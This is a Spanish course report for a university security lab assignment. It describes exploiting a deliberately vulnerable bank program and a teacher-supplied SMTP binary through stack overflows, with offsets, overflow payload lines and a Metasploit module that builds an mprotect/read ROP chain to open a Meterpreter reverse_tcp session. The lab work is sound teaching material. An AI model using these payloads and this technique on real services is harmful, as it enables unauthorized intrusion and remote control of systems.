# Trabajo Final SSI

**Integrantes:** Angelo Gabriel Manrique Rangel y Enrique Molina Alfonso
**Grupo:** 27

## Parte 1

### Compilación

El proyecto incluye un **Makefile** con dos objetivos:

- `make` — binario normal, con protecciones activas (canario, PIE).
- `make vuln` — binario vulnerable para la fase de explotación.

El objetivo `vuln` añade estos flags respecto a la compilación normal:

- **`-fno-stack-protector`**: elimina el canario de pila, para que el desbordamiento no se detecte antes de sobrescribir la dirección de retorno.
- **`-z execstack`**: marca la pila como ejecutable.
- **`-no-pie`**: desactiva la independencia de posición, de modo que las direcciones de las funciones (incluida `win()`) son fijas en cada compilación, facilitando el salto directo sin filtrar direcciones.

Compilación normal: `make clean && make`. Para explotación: `make clean && make vuln`.

### Ejecución

El programa se ejecuta con `./buck_bank`. La temática es un banco llamado **Buck Bank**: una TUI con menú principal desde el que se accede a gestión de usuarios, gestión de datos (cuentas bancarias), gestión de ficheros, cajero automático y módulo de procesamiento. Los datos (`usuarios.dat` y `cuentas.dat`) se cargan al iniciar y se guardan al salir. El exploit se lanza con `python3 exploit.py`.

### Explotación y localización de la vulnerabilidad

La vulnerabilidad se introdujo deliberadamente en el módulo del cajero (**`cajero.c`**), en la función **`pantalla_transferencia()`**, dentro del flujo de *Transferencia entre cuentas*. El campo **Concepto** se lee con **`leer_sin_limite()`** (en **`vulnerable.c`**), que copia caracteres de la entrada estándar en un buffer de pila de 64 bytes (`char concepto[64]`) sin comprobar el tamaño disponible, permitiendo un desbordamiento que sobrescribe la dirección de retorno.

Como objetivo se definió **`win()`** (en `vulnerable.c`), que lee `./flag.txt` y lo escribe por salida estándar con `open`/`read`/`write`. No se invoca en el flujo normal; solo existe compilada en el binario para ser alcanzada mediante el desbordamiento.

### Cálculo del offset hasta la dirección de retorno

Para determinar los bytes de relleno necesarios se desarrolló un script auxiliar (**`find_offset.py`**) basado en **pwntools**: genera un patrón cíclico con `cyclic()`, interactúa automáticamente con la TUI (crea dos cuentas de prueba y navega hasta la transferencia) y envía dicho patrón en el campo *Concepto*. Tras el desbordamiento fuerza la finalización del proceso para generar un *core dump*, invoca `gdb` sobre él y extrae mediante *backtrace* el valor corrupto de la dirección de retorno; finalmente lo compara con el patrón original usando `cyclic_find()`, obteniendo el desplazamiento exacto:

```
OFFSET = 152   # bytes de relleno antes de la direccion de retorno
```

Automatizarlo evita repetir manualmente con gdb un proceso tedioso y propenso a errores: basta reejecutar el script tras cada recompilación.

### Localización de la función `win()`

Al ser un binario sin PIE (`-no-pie`), las direcciones de las funciones son fijas y se obtienen de la tabla de símbolos:

```
nm buck_bank | grep " win$"
0000000000405f67 T win
```

### Construcción del payload

```
payload = b"A" * OFFSET + p64(WIN_ADDR)
```

Es decir, 152 bytes de relleno seguidos de la dirección de `win()` en *little-endian* de 8 bytes, que sobrescribe exactamente la dirección de retorno de la pila.

### Automatización del exploit

Desarrollado en **Python** con **pwntools**, automatiza toda la interacción con la TUI: acepta la bienvenida, crea dos cuentas de prueba (necesarias para llegar a la transferencia) y navega hasta *Cajero → Transferencia entre cuentas*, enviando el payload en *Concepto*. Como los campos origen/destino quedan corruptos, la transferencia (`gd_transferir`) falla y aparece una pantalla de pausa antes del `return` vulnerable; el exploit envía un ENTER adicional para completar el retorno y saltar a `win()`, que muestra el contenido de `flag.txt`:

```
flag{prueba_local}
```

### Nota sobre portabilidad

El offset y la dirección de `win()` dependen de la disposición de variables en la pila y del linker, por lo que varían entre versiones de gcc/glibc. Tras cada recompilación hay que recalcular el offset (`find_offset.py`), localizar `win()` (`nm buck_bank | grep " win$"`) y actualizar `OFFSET` y `WIN_ADDR` en `exploit.py` (líneas 35–48).

## Parte 2

El objetivo es desarrollar un exploit contra el binario `smtp1.32.bin` proporcionado por el profesorado, que redirija la ejecución hacia `execute_cmd()` para recuperar la flag de `/flag/flag.txt`. Como exige el enunciado, el exploit acepta la IP como primer argumento y el puerto como segundo.

### Análisis del binario

Analizado con `file` y `nm`: es un ELF de 32 bits (i386), enlazado estáticamente y *no stripped* (conserva símbolos). Sin PIE, todas las direcciones son fijas, lo que permite saltar directamente a una función conocida. Contiene `execute_cmd()` en la dirección fija `0x08049df4`, que ejecuta internamente `system("/bin/sh")`; como el proceso tiene entrada y salida redirigidas al socket (vía socat), alcanzarla da una shell por la propia conexión.

```
nm smtp1.32.bin | grep -w execute_cmd  ->  08049df4 T execute_cmd
```

### Localización de la vulnerabilidad

El servicio implementa un servidor SMTP simplificado; la vulnerabilidad está en `read_data()`, que procesa el cuerpo del mensaje tras `DATA` con `scanf("%[^.]", buf)`, siendo `buf` un buffer de pila de 264 bytes (`ebp-0x108`) sin control de tamaño. `%[^.]` lee cualquier carácter distinto de `.` (saltos de línea incluidos) hasta el primer punto, así que un cuerpo largo y sin puntos desborda el buffer y sobrescribe la dirección de retorno.

Para alcanzar la lectura vulnerable hay que avanzar la máquina de estados del servidor, ya que `read_data()` solo se invoca tras los comandos de remitente y destinatario:

```
HELO -> MAIL FROM: -> RCPT TO: -> DATA
```

### Cálculo del offset

El buffer está en `ebp-0x108` (264 bytes desde la base del marco); sumando los 4 bytes de `%ebp` guardado, se necesitan 268 bytes de relleno para alcanzar la dirección de retorno. Se verificó enviando un patrón cíclico como cuerpo y comprobando el valor en EIP al fallar:

```
OFFSET = 268   # bytes de relleno antes de la direccion de retorno
```

### Construcción del payload

La dirección de retorno se sobrescribe con la de `execute_cmd()`. El payload son 268 bytes de relleno seguidos de dicha dirección en *little-endian* de 4 bytes:

```
payload = b"A" * 268 + p32(0x08049df4)
```

Ningún byte del payload puede ser `0x2e` (`.`), pues cortaría el `scanf("%[^.]")`; ni el relleno (`A` = `0x41`) ni la dirección (`f4 9d 04 08`) lo contienen. Tras él se envía `".\n.\n"`: el primer punto corta el `scanf` vulnerable y la línea con solo un punto cierra `DATA`, haciendo que `read_data()` retorne y la ejecución salte a `execute_cmd()`.

### Detalle sobre el buffering de la entrada

`execute_cmd()` lanza `system("/bin/sh")`, y esa shell lee del mismo descriptor que el servidor (el socket). Si los comandos se envían en el mismo bloque que el payload, glibc los consume en su buffer interno durante el `scanf` y la shell nunca los ve, por lo que el proceso termina sin ejecutar nada. La solución es enviarlos en un envío posterior e independiente, con una breve pausa, para que lleguen cuando `/bin/sh` ya esté leyendo; el exploit lo implementa en dos fases.

### Ejecución en local

Como el servicio real se publica mediante socat, en local se emula con `servir.py`, un sustituto escrito en Python que no requiere permisos de administrador y expone el binario en un puerto TCP:

```
python3 servir.py 4300 ./smtp1.32.bin
python3 exploit2.py 127.0.0.1 4300 --cmd "cat /flag/flag.txt"
```

El exploit realiza el saludo SMTP, envía el desbordamiento con la dirección de `execute_cmd()`, obtiene una shell por el socket y ejecuta el comando indicado; en local la shell se obtuvo con privilegios de root (uid=0), confirmando la ejecución de código y la validez de la cadena.

### Ejecución contra el servicio remoto

Contra el servicio del laboratorio, el exploit se lanza con la dirección y el puerto asignados al grupo. Por defecto ejecuta `cat /flag/flag.txt`, imprimiendo el contenido de la flag remota:

```
python3 exploit2.py 10.6.31.40 <puerto>
```

Esa flag es la que se entrega por la plataforma web de la asignatura. La explotación redirige el flujo hacia `execute_cmd()`, que abre una shell por la conexión y permite ejecutar comandos arbitrarios en el sistema objetivo.

## Parte 3

### Análisis previo y justificación técnica

Antes de diseñar la solución se analizó el binario con **`checksec`**: arquitectura i386, enlazado estático, NX activo y sin PIE; el canario reportado no afecta a la función vulnerable.

Con NX activo no es posible ejecutar *shellcode* en la pila, la limitación que distingue esta parte de la anterior. La solución aprovecha dos propiedades del binario (**enlazado estático** y **sin PIE**) encadenando dos llamadas tipo ***ret2libc***:

1. `mprotect(bss_addr, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC)`: vuelve ejecutable una página fija del segmento `.bss`.
2. `read(0, bss_addr, 0x400)`: lee del socket (fd 0, con stdin/stdout redirigidos al socket) y deposita los datos en esa misma página, ya ejecutable.

Al retornar `read()`, la ejecución salta a `bss_addr`, donde está el payload que **Metasploit** genere; la técnica es independiente del payload concreto, pues funciona igual con una shell simple que con **Meterpreter**, cumpliendo el requisito de compatibilidad del enunciado.

Las direcciones (`mprotect`, `read`) se obtuvieron con `nm`; la dirección de página en `.bss` se calculó alineando a `0x1000` el inicio del segmento. Se comprobó que ninguna constante contiene el byte `0x2e` (`.`), que corta el `scanf` vulnerable.

### Desarrollo del módulo `exploit_pwnsmtp.rb`

El módulo se implementa como clase `Msf::Exploit::Remote` con el *mixin* `Msf::Exploit::Remote::Tcp`. La info del target almacena los valores del análisis (offset, direcciones de `mprotect`, `read` y `.bss`) y el gadget de enlace; la construcción de la cadena ROP queda aislada en `build_rop_chain`.

El método `exploit` reproduce la secuencia SMTP de la Parte 2 (`HELO → MAIL FROM → RCPT TO → DATA`), envía el relleno y la cadena ROP terminada en `".\n.\n"` para disparar el desbordamiento, y envía `payload.encoded` en un envío de socket independiente, recibido por la llamada a `read()` de la cadena ROP. Se declara `BadChars => "\x2e"` para que Metasploit excluya ese byte de cualquier payload o encoder.

### Ejecución en local

Como en la Parte 2, el servicio se emula con `servir.py`:

1. Levantar el servicio: `python3 servir.py 4300 ./smtp1.32.bin`. Abrir otra terminal para los pasos siguientes.
2. Copiar el módulo a la ruta personalizada: `cp exploit_pwnsmtp.rb ~/.msf4/modules/exploits/linux/misc/exploit_pwnsmtp.rb`.
3. Ejecutar `msfconsole`, escribir `reload_all` hasta ver `msf>`, y luego `use exploit/linux/misc/exploit_pwnsmtp`.
4. Configurar objetivo y payload:

   ```
   set RHOST 127.0.0.1
   set RPORT 4300
   set PAYLOAD linux/x86/meterpreter/reverse_tcp
   set LHOST 127.0.0.1
   set LPORT 4444
   exploit
   ```

5. Resultado esperado: el módulo imprime su progreso y finalmente `Meterpreter session N opened`.
6. Verificación: `sysinfo` y `getuid` devuelven información del sistema comprometido y `getpid` un PID válido; con `shell` se comprueba el acceso real al sistema de ficheros.

## Problemas durante el desarrollo

1. La dirección de `win()` (y a veces el offset) cambiaba al recompilar el binario de la Parte 1, por lo que el exploit fallaba sin motivo aparente. Identificada la causa, adoptamos la rutina de recalcular ambos valores con `find_offset.py` y `nm` antes de cada relanzamiento.
2. La descarga e instalación de Metasploit resultó más lenta y pesada de lo esperado, lo que retrasó el arranque de la Parte 3.
3. Para recuperar la flag remota de la Parte 2 no la encontrábamos en `/flag/flag.txt`; tras un rato descubrimos que la ruta real era `/flags/flag.txt` (con «s»), una diferencia fácil de pasar por alto.
4. Buena parte del código (el programa de la Parte 1 y los scripts de apoyo) se desarrolló con ayuda de IA, por lo que hubo que revisarlo y refactorizarlo a fondo, investigando fragmentos cuyo comportamiento no era evidente; todo ello llevó bastante tiempo.
5. La depuración del módulo de Metasploit (`.rb`) consumió mucho tiempo porque cada intento tardaba en ejecutarse de principio a fin. No funcionó a la primera, así que dedicamos tiempo a depurarlo con gdb y con apoyo de la IA.
